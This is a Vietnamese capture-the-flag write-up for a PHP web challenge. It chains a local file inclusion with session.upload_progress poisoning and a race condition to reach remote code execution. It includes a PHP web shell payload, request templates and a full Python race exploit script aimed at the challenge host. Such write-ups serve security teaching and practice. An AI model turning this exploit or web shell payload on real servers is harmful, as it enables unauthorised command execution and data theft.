## FindMeMore

**Author**: carax49<br>
**Date**: 2026-12-19

## Overview

- Category: Web Exploitation
- Flag format: AJCCBC{...}

## Summary

`download.php` có một bộ lọc chống path-traversal được làm rất chặt và đây là một con mồi nhử (decoy). Lỗ hổng thật sự nằm ở LFI trong `index.php?page=`, cho phép include một file bất kỳ đã tồn tại trên hệ thống, ví dụ như `/tmp/sess_<PHPSESSID>`. Bằng cách lợi dụng tính năng `session.upload_progress` của PHP thông qua chức năng upload file dạng multipart ở form feedback, tôi có thể chèn mã PHP vào file session tạm, sau đó đua (race) request LFI với request upload để đạt được RCE.

Tên flag tham chiếu đến CVE-2026-109619, một lỗ hổng PHP có thật được công bố vào tháng 10 năm 2026 trong advisory "PHP2Shell". CVE đó là một lỗi use-after-free trong tính năng upload-progress của PHP core, nơi PHP lưu các con trỏ thô (raw pointer) vào bảng băm (hash table) của session rồi sau đó huỷ bảng băm mà không cập nhật lại các con trỏ này, có thể bị khai thác thành RCE mà không cần đến LFI. Challenge này mượn lại chính cơ chế `PHP_SESSION_UPLOAD_PROGRESS` đó nhưng cho một kiểu tấn công đơn giản và kinh điển hơn: thay vì kích hoạt use-after-free, nó chỉ đơn giản là ghi payload PHP vào file session rồi dùng LFI để include và thực thi trực tiếp.

## Solution

### Bước 1: Xác định lỗ hổng LFI

Bài viết về upload-progress cố tình gợi ý:

- PHP `session.upload_progress` ghi dữ liệu vào `/tmp/sess_<SESSION_ID>`
- Cơ chế load view theo kiểu module thông qua `index.php?page=...`

Tham số `page` cho phép include các đường dẫn local bất kỳ. Thử nghiệm với một session ID hợp lệ cho thấy rõ một "oracle" để kiểm tra sự tồn tại của file:

- `GET /index.php?page=/tmp/sess_<existing_id>` → `200`, độ dài body là `0` (file được include)
- `GET /index.php?page=/tmp/sess_<missing_id>` → `200`, trả về trang chủ mặc định (`15026` bytes)

Traversal cũng hoạt động, ví dụ `page=../../tmp/sess_<id>`. Trong khi đó `download.php?doc=...` chặn `..`, `/` và `\` bằng mã `403`, nên đây không phải hướng khai thác chính.

### Bước 2: Đầu độc file session qua upload progress

Khi một request multipart chứa một field tên là `PHP_SESSION_UPLOAD_PROGRESS` kèm theo cookie `PHPSESSID`, PHP sẽ ghi dữ liệu telemetry của quá trình upload vào `/tmp/sess_<PHPSESSID>` trong lúc file đang được upload.

Giá trị của field này sẽ trở thành một phần của session key:

```text
upload_progress_<?php system($_GET["c"]);?>|a:5:{...}
```

Nếu include file này thông qua LFI, PHP sẽ thực thi payload. Vì cơ chế dọn dẹp (cleanup) sẽ xoá entry progress này ngay sau khi upload hoàn tất, nên tôi cần đua (race) các request include đồng thời với một request upload bị giới hạn tốc độ (rate-limited).

Cấu trúc request liên quan:

```http
POST /index.php?page=feedback.php HTTP/1.1
Cookie: PHPSESSID=<SID>

PHP_SESSION_UPLOAD_PROGRESS=<?php system($_GET["c"]);?>
... other form fields ...
attachment=@large_file
```

Sau đó liên tục gửi:

```http
GET /index.php?page=/tmp/sess_<SID>&c=cat%20/home/ctfplayer/flag.txt
```

### Bước 3: Hoàn thiện exploit

Script dưới đây sẽ bắt đầu một request upload chậm 2 MB, đua nó với các request include LFI, và in ra flag.

```python
#!/usr/bin/env python3

import os
import re
import subprocess
import tempfile
import threading
import time
import urllib.parse
import urllib.request

TARGET = "http://3.1.224.56:10050"
PAYLOAD = '<?php system($_GET["c"]);?>'
CMD = "cat /home/ctfplayer/flag.txt"


def make_upload_file(size=2 * 1024 * 1024):
    fd, path = tempfile.mkstemp(prefix="upload_", suffix=".bin")
    with os.fdopen(fd, "wb") as f:
        f.write(b"A" * size)
    return path


def attempt(upload_file, worker_count=8):
    sid = "race" + str(int(time.time() * 1000))
    include_url = TARGET + "/index.php?" + urllib.parse.urlencode(
        {"page": "/tmp/sess_" + sid, "c": CMD}
    )
    stop = threading.Event()
    found = []
    lock = threading.Lock()

    def upload():
        subprocess.run(
            [
                "curl", "-sS", "--max-time", "85", "--limit-rate", "60k",
                "-o", "/dev/null",
                "-b", "PHPSESSID=" + sid,
                "--form-string", "PHP_SESSION_UPLOAD_PROGRESS=" + PAYLOAD,
                "-F", "sender_name=A",
                "-F", "sender_email=a@b.c",
                "-F", "subject=S",
                "-F", "message=M",
                "-F", f"attachment=@{upload_file};filename=big.bin",
                TARGET + "/index.php?page=feedback.php",
            ],
            check=False,
        )
        time.sleep(1.0)
        stop.set()

    def worker():
        while not stop.is_set():
            try:
                with urllib.request.urlopen(include_url, timeout=6) as resp:
                    data = resp.read()
                m = re.search(rb"AJCCBC\{[^}]+\}", data)
                if m:
                    with lock:
                        if not found:
                            found.append(m.group(0).decode())
                    stop.set()
                    return
            except Exception:
                pass
            time.sleep(0.05)

    upload_thread = threading.Thread(target=upload, daemon=True)
    upload_thread.start()
    time.sleep(0.5)

    workers = [threading.Thread(target=worker, daemon=True)
               for _ in range(worker_count)]
    for t in workers:
        t.start()
    for t in workers:
        t.join(timeout=85)

    stop.set()
    upload_thread.join(timeout=5)
    return found[0] if found else None


def main():
    upload_file = make_upload_file()
    try:
        for i in range(1, 4):
            print(f"[*] Attempt {i}...")
            flag = attempt(upload_file)
            if flag:
                print("[+] Flag:", flag)
                return
        print("[-] Race failed, try again with lower --limit-rate")
    finally:
        os.unlink(upload_file)


if __name__ == "__main__":
    main()
```

Request upload nằm trong giới hạn `8 MB` của chức năng feedback, và tuỳ chọn `--limit-rate 60k` giúp giữ cho file session progress tồn tại đủ lâu để các request LFI kịp "chạm" vào nó.

Ngữ cảnh RCE đã xác nhận:

```text
uid=1001(ctfplayer) gid=1001(ctfgroup) groups=1001(ctfgroup)
/app/src
```

## What we learned

- Một bộ lọc được làm chặt hơn hẳn phần còn lại của ứng dụng thường chính là con mồi nhử — nên kiểm tra các endpoint ít được bảo vệ hơn trước tiên.
- `session.upload_progress` kết hợp với LFI vẫn là một hướng RCE kinh điển, độc lập với lỗ hổng use-after-free mới hơn là `CVE-2026-109619`.
- Một race condition chỉ cần một khoảng thời gian (timing window) đủ rộng (làm chậm upload lại) và đủ số request đồng thời để "trúng" vào khoảng đó.

## Flag

```text
AJCCBC{php_upload_progress_session_rce_cve_2026_109619_Rn2YBAlU26c09Z33}
```